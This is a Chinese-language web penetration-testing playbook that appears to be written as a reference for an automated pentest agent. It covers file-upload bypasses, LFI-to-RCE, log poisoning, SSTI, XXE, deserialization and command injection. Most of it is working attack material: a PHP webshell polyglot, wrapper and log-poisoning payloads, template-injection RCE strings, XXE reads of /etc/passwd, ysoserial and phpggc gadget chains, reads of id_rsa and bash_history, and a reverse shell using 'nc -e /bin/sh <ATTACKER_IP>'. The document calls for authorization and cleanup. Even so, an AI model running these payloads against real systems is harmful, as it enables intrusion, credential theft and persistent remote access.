# Web 文件链与模板/反序列化 RCE — 实战手册 (web-rce)
> 维护说明：本手册为 Aegis 通用战术参考，命令以本机 Kali 工具链实测为准；修改请同步 SKILL.md 索引与 docs/designs/60-常规渗透测试技能缺漏审计与参考库补全方案.md。

> 占位符：`<HOST>` `<PORT>` `<URL>` `<UPLOAD_PATH>` `<PARAM>` `<SHELL_PATH>`。所有写文件/投毒动作仅限授权目标，验证后立即清理。

## 上传扩展名与内容类型绕过 (Upload Bypass) <a id="upload-bypass"></a>

### 1. 适用场景
- 存在 `multipart/form-data` 上传点；服务端对扩展名、`Content-Type` 或魔术字节做校验。

### 2. 标准排查作业流 (SOP)

```bash
# 0) 先建立基线：正常图片上传的响应（路径/URL/大小限制/错误文案）
curl -s -i -m 10 -F "file=@/tmp/normal.png" "http://<HOST>:<PORT>/<UPLOAD_PATH>"

# 1) 扩展名变体（同一内容，逐类少量尝试）
for name in probe.php probe.pHp probe.php5 probe.phtml probe.php.jpg probe.jpg.php 'probe.php.' 'probe.php%00.jpg'; do
  code=$(curl -s -o /tmp/up_resp.txt -w '%{http_code}' -m 10 \
    -F "file=@/tmp/probe.png;filename=$name" -F "type=image/png" \
    "http://<HOST>:<PORT>/<UPLOAD_PATH>")
  echo "$name -> $code $(head -c 120 /tmp/up_resp.txt | tr -d '\n')"
done
```

`/tmp/probe.png` 建议做成「GIF89a + PHP 代码」的多语言文件，绕过只看魔术字节的校验：

```bash
printf 'GIF89a<?php echo "AEGIS_MARK"; system($_GET["c"]); ?>' > /tmp/probe.png
file /tmp/probe.png     # 应显示 GIF image data
```

`.htaccess` 覆盖（Apache + `AllowOverride` 开启时）：

```apache
AddType application/x-httpd-php .aegis
```

上传后再传 `probe.aegis`，访问验证；验证后必须删除 `.htaccess` 或恢复原文件。

### 3. 验证判据 (Oracle)
- 上传响应泄露可访问 URL/路径；
- 访问该 URL 返回 `AEGIS_MARK`（说明被当脚本执行），或 `?c=id` 返回 `uid=`；
- 仅「上传成功」或「200」不构成 webshell 执行成功。

### 4. 注意事项与限制
- 目录不可访问时，先找同站点静态目录/下载接口映射；
- 文件名可穿越（`../../`）时优先尝试写入 Web 根，但必须记录原路径并清理；
- 最多 2~3 类变体，失败即转包含/其他入口，禁止刷几十个后缀。

---

## 文件包含到 RCE (LFI → RCE) <a id="lfi-to-rce"></a>

### 1. 适用场景
- `?<PARAM>=` 可读任意文件且报错/行为表明是 `include()`/`require()`，而非纯读取。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 确认包含语义：读系统文件 + 观察是否执行（而非只回显文本）
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../etc/passwd" | head -5

# 2) PHP wrapper 读取源码（base64 防执行）
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=php://filter/convert.base64-encode/resource=index.php" | base64 -d | head -40

# 3) data:// / php://input（需 allow_url_include=On）
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=data://text/plain,<?php echo 'AEGIS_MARK'; system(\$_GET['c']); ?>"
curl -s -m 8 -X POST --data '<?php echo "AEGIS_MARK"; system($_GET["c"]); ?>' \
  "http://<HOST>:<PORT>/?<PARAM>=php://input"

# 4) /proc 与 session（无需 allow_url_include）
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../proc/self/environ" | head -5
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../proc/self/cmdline" | tr '\0' ' '
```

高价值读取目标：应用配置（DB 凭据）、`.ssh/id_rsa`、`~/.bash_history`、`/etc/passwd`、`/proc/self/environ`、日志文件、session 目录。

### 3. 验证判据 (Oracle)
- wrapper 读取返回 base64 可解码的应用源码；
- `data://`/`php://input` 返回 `AEGIS_MARK`；
- 日志/session 投毒后 include 返回命令输出。

### 4. 注意事项与限制
- `file_exists()` 先于 `include()` 时 wrapper 会失效，直接转日志/session 投毒；
- 过滤器链（`php_filter_chain_generator.py`）需联网获取脚本；离线环境不要硬等，转投毒路径；
- 读取大文件（>1MB）会拖慢响应，用 `php://filter` 或 `head` 限制。

---

## 日志投毒 (Log Poisoning) <a id="log-poisoning"></a>

### 1. 适用场景
- LFI 可包含日志文件，且 Web 服务器把可控字段（UA/URI/Referer）原样写入日志。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 一次成型注入（避免中间请求污染日志导致 PHP 解析致命错误）
curl -s -m 8 "http://<HOST>:<PORT>/" \
  -H 'User-Agent: <?=system($_GET[1])?>'

# 2) 立即包含日志并触发命令（注意 & 需作为独立参数传入）
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../var/log/apache2/access.log&1=id"
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../var/log/nginx/access.log&1=id"
```

五条铁律（违反其一通常直接失败）：
1. payload 避开双引号（Apache 会转义 `"`，破坏 PHP 标签）；
2. `short_open_tag=On` 时日志里任何 `<?` 都会被解析，脏日志需重启服务清空；
3. 一次请求完成注入，不要先发探测请求；
4. `file_exists()` 会挡 `php://`，日志路径用真实相对路径；
5. 含日志后若报 parse error，说明日志已被历史脏 payload 污染，重启服务再试。

替代投毒点：session 文件（`/tmp/sess_<SID>`）、邮件 spool（`/var/spool/mail/<USER>`）、`/proc/self/environ`（UA 注入）。

### 3. 验证判据 (Oracle)
- 包含日志的响应中出现 `uid=` 或自定义标记；
- 若只回显日志原文而未执行，说明该文件未被 `include`（回到 §lfi-to-rce 重新判定）。

### 4. 注意事项与限制
- 投毒完成后清理：删除自己写入的日志行不现实，至少停止继续注入并在报告中说明；
- 不要向日志写入大段脚本（易触发 WAF/日志轮转）。

---

## 模板注入 (SSTI) <a id="ssti"></a>

### 1. 适用场景
- 用户输入被服务端模板引擎渲染（邮件模板、报表、错误页、`Hello {{name}}`）。

### 2. 标准排查作业流 (SOP)

```bash
# 可选：tplmap 自动识别引擎并验证（注入点用 * 标记）
tplmap -u "http://<HOST>:<PORT>/?<PARAM>=*" --level 3 2>&1 | head -30
# 确认引擎后可让其直接执行命令（需授权）
tplmap -u "http://<HOST>:<PORT>/?<PARAM>=*" --os-cmd 'id' 2>&1 | tail -20

# 四连探针：一次请求内分别观察返回值
for p in '{{7*7}}' '${7*7}' '#{7*7}' '<%= 7*7 %>'; do
  echo "== $p"; curl -s -m 8 -G "http://<HOST>:<PORT>/" --data-urlencode "<PARAM>=$p" | head -c 300; echo
done
```

判引擎（49 出现即命中）：
- `{{7*7}}` → `49`：Jinja2 / Twig / Nunjucks；
- `${7*7}` → `49`：Freemarker / Velocity / JSP EL；
- `#{7*7}` → `49`：Ruby ERB / Thymeleaf（部分）；
- `<%= 7*7 %>` → `49`：ERB / EJS。

按引擎最小验证（命令回显优先）：

```text
Jinja2 : {{ cycler.__init__.__globals__.os.popen('id').read() }}
Twig   : {{ ['id']|filter('system') }}
Freemarker: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
SpEL   : T(java.lang.Runtime).getRuntime().exec('id')
ERB    : <%= `id` %>
```

### 3. 验证判据 (Oracle)
- 数学探针返回计算结果（不是原样回显 payload）；
- RCE 需返回 `uid=` 或带外命中。

### 4. 注意事项与限制
- 原样回显 `{{7*7}}` = 未渲染，不是 SSTI；
- 沙箱环境（Jinja SandboxedEnvironment）需换绕过链，失败 2 次即止损并转其他入口；
- 不同引擎语法不通用，禁止把 Jinja2 payload 盲打到 Freemarker。

---

## XXE 实体注入 (XXE) <a id="xxe"></a>

### 1. 适用场景
- 接口接收 XML（`Content-Type: application/xml`/`text/xml`），或上传/解析 SVG、DOCX、XLSX、SOAP。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 经典回显
curl -s -m 10 -X POST "http://<HOST>:<PORT>/<XML_API>" -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
XML

# 2) 无回显：参数实体带外（需可控外部 DTD 或 DNSLog）
#    payload 内引用 http://<YOUR_HOST>/evil.dtd，evil.dtd 中再 %file; 外带

# 3) XInclude（当 DOCTYPE 被过滤但解析器支持 XInclude）
curl -s -m 10 -X POST "http://<HOST>:<PORT>/<XML_API>" -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
XML

# 4) SVG 上传型
curl -s -m 10 -F 'file=@/tmp/xxe.svg;type=image/svg+xml' "http://<HOST>:<PORT>/<UPLOAD_PATH>"
```

`/tmp/xxe.svg`：
```xml
<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&x;</text></svg>
```

### 3. 验证判据 (Oracle)
- 响应体出现 `/etc/passwd` 内容或目标文件片段；
- 带外：DNS/HTTP 服务器收到解析器请求（含实体内容）。

### 4. 注意事项与限制
- `Content-Type` 必须是 XML 类，JSON 接口需转 `application/xml` 尝试；
- 文件型（docx/xlsx）需先解压改 `word/document.xml` 再重打包；
- 盲 XXE 依赖外部 DTD 托管，若无外网可达则只报「存在解析行为」不硬打。

---

## 反序列化识别 (Deserialization) <a id="deserialization"></a>

### 1. 适用场景
- Cookie/隐藏字段/请求体出现 base64 或二进制序列化数据；报错栈含 `unserialize`/`ObjectInputStream`/`BinaryFormatter`/`pickle`。

### 2. 标准排查作业流 (SOP)

```bash
# 魔数快速识别
# PHP   : O:4:"User":2:{...}   或 a:2:{...}
# Java  : base64 以 rO0AB 开头；hex 以 AC ED 00 05 开头
# .NET  : base64 以 AAEAAAD///// 开头
# Python: 原始字节 \x80\x04 / \x80\x05（pickle）

# 解码 Java 序列化流头部（确认协议版本）
printf '%s' '<B64>' | base64 -d | xxd -l 32
```

利用前提（必须逐条满足才继续）：
1. 能定位反序列化入口（参数名/字段）；
2. 目标 classpath/依赖有可用 gadget（源码、`pom.xml`、报错类名可证）；
3. 能构造合法序列化流（本机已装 `ysoserial` 与 `phpggc`；仍需目标 classpath/依赖与链匹配，不能盲打）。

```bash
# Java：先列可用链，再按目标依赖选（无依赖探测可用 URLDNS）
ysoserial 2>&1 | sed -n '/Payload/,$p' | head -40
ysoserial URLDNS 'http://<COLLAB_DOMAIN>/probe' > /tmp/yso.bin      # 探测反序列化点，无需目标依赖
ysoserial CommonsCollections5 'id' > /tmp/yso.bin                  # 需目标存在 commons-collections:3.1
xxd -l 8 /tmp/yso.bin                                              # 应以 aced 0005 开头

# PHP：列链 → 按框架选 → 生成序列化串 / phar
phpggc -l 2>/dev/null | grep -iE 'laravel|symfony|monolog|guzzle' | head -20
phpggc Monolog/RCE1 system 'id' 2>/dev/null > /tmp/phpggc.txt
phpggc -p phar -o /tmp/evil.phar Monolog/RCE1 system 'id' 2>/dev/null   # 生成 phar 用于文件操作触发
```

注意：`phpggc` 在 PHP 8.4 下会向 stderr 打 deprecation 警告，**必须 `2>/dev/null`** 再取序列化串；`ysoserial` 包装器**优先使用 Java 11**（原始目标运行时），缺失时回退默认 JDK 并加 `--add-opens`。已验证 `URLDNS/CommonsCollections1/5/6/CommonsBeanutils1/Spring1` 可正常生成。

### 3. 验证判据 (Oracle)
- 提交篡改后的序列化数据，服务端行为改变（延迟/报错/带外命中）；
- 命令执行需有回显或带外，不以「报错变化」定论。

### 4. 注意事项与限制
- 无源码/无依赖证据时只做识别与上报，禁止盲跑 gadget；
- 序列化数据可能被签名/加密，先确认是否可读再谈篡改。

---

## webshell 验证与清理 (Webshell Verify & Cleanup) <a id="webshell-verify"></a>

### 1. 适用场景
- 已上传脚本或写入文件，需要确认「确实执行」并固化通道。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 最小执行验证：固定标记 + 单条命令
curl -s -m 8 "http://<HOST>:<PORT>/<SHELL_PATH>?c=id"
# 期望：AEGIS_MARK + uid=... 回显

# 2) 若被 WAF 拦，改参数名/编码一次即止
curl -s -m 8 "http://<HOST>:<PORT>/<SHELL_PATH>?cmd=id"

# 3) 固化通道：统一按 web-inspect#channel-consolidation 执行（SSH 公钥优先，无 SSH 再反弹 Shell）
#    本手册不重复生成密钥，避免 -N 引号与密钥路径漂移

# 4) 清理
curl -s -m 8 "http://<HOST>:<PORT>/<SHELL_PATH>?c=rm%20-f%20<ABS_PATH>"
```

### 3. 验证判据 (Oracle)
- 标记字符串 + 命令输出同时出现；
- 固化通道能独立执行 `id` 且不依赖原始漏洞点。

### 4. 注意事项与限制
- webshell 命名避免明显特征，但**不要**伪装成系统文件（清理困难）；
- 验证完成后必须删除脚本与上传的辅助文件，报告中注明清理动作；
- 同一个 shell 不要反复上传多个变体，避免触发文件监控告警。

---

## 操作系统命令注入与参数拼接测试 (OS Command Injection / RCE) <a id="command-injection"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- Web 接口或自定义 TCP 文本协议接口（如管理终端、查看文件/网络诊断端点）接收参数并在后台调用系统 Shell 执行；
- 后端缺乏严格白名单校验或参数未转义，直接拼接到 `system()`、`exec()` 或 `popen()` 中。

### 2. 标准探测作业流 (SOP)
1. **多重分隔符与拼接探针**：
   在参数后尝试经典 Shell 拼接符，测试是否触发第二条命令执行：
   ```bash
   # Web 接口探针（分号、管道符、逻辑与/或、子 Shell）
   curl -s -i "http://<TARGET_HOST>:<PORT>/endpoint?file=test;id;"
   curl -s -i "http://<TARGET_HOST>:<PORT>/endpoint?file=test|id"
   curl -s -i "http://<TARGET_HOST>:<PORT>/endpoint?file=test\$(id)"

   # 自定义网络协议 / 原始端口探针 (通过 nc 管道发送单行注入)
   printf "VIEW test.txt; id;\n" | nc -w 3 <TARGET_HOST> <PORT>
   printf "DEBUG\nVIEW notes.txt; id;\n" | nc -w 3 <TARGET_HOST> <PORT>
   ```
2. **反向 Shell 验证与非交互命令回显**：
   若无直接回显（盲注），通过带外回连或端口监听验证执行：
   ```bash
   # 测试带外连通性
   printf "VIEW test.txt; nc -e /bin/sh <ATTACKER_IP> <PORT>;\n" | nc -w 3 <TARGET_HOST> <PORT>
   ```

### 3. 验证判据 (Oracle)
- 响应报文中明确返回操作系统凭据特征：如 `uid=[0-9]+.*gid=[0-9]+`，或操作系统版本、当前用户名（`whoami`）。

### 4. 作业红线
- 严禁执行具有破坏性、覆盖性或不可逆的命令（如 `rm`、`mkfs`、系统关机重启等）；探测必须以只读命令（`id`, `whoami`, `uname -a`）为唯一验收标准。

---
